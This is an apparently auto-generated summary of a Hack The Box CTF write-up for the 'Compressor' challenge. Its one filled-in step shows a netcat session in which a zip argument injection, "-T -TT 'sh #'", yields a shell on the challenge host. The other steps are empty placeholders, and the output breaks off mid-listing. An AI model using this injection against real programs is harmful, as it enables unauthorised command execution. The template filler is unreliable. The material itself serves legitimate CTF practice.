# Compressor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D86BC4982DC1AEB`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Challenges/Misc/Compressor/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Misc/Compressor/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Compressor.

## Concept

Reproduce the documented solution for Compressor and recover the flag.

## Objective

Reproduce the documented solution for Compressor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(randark ㉿ kali)-[~]
└─$ nc {target_ip} 42473

[*] Directory to work in: P0V6S4WIdBFtxJaxC2lvaNx4RY7xttki

Component List:

+===============+
|               |
|  1. Head  🤖  |
|  2. Torso 🦴   |
|  3. Hands 💪  |
|  4. Legs  🦵   |
|               |
+===============+

[*] Choose component: 1

[*] Sub-directory to work in: P0V6S4WIdBFtxJaxC2lvaNx4RY7xttki/Head

Actions:

1. Create artifact
2. List directory    (pwd; ls -la)
3. Compress artifact (zip .zip  )
4. Change directory  (cd )
5. Clean directory   (rm -rf ./*)
6. Exit

[*] Choose action: 1

Insert name: a

Insert content: a

[+] Artifact [a] was created successfuly!

Actions:

1. Create artifact
2. List directory    (pwd; ls -la)
3. Compress artifact (zip .zip  )
4. Change directory  (cd )
5. Clean directory   (rm -rf ./*)
6. Exit

[*] Choose action: 3

Insert .zip: a
Insert : a
Insert : -T -TT 'sh #'
  adding: a (stored 0%)
whoami
ctf
ls -lh
total 8K
-rw-r--r--    1 ctf      ctf            1 Mar 11 12:04 a
-rw-------    1 ctf      ctf          153 Mar 11 12:04 ziiFGlKP
cd /
ls -lh
total 60K
drwxr-xr-x    1 root     root        4.0K Nov 30

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Challenges/Misc/Compressor/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Misc/Compressor/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
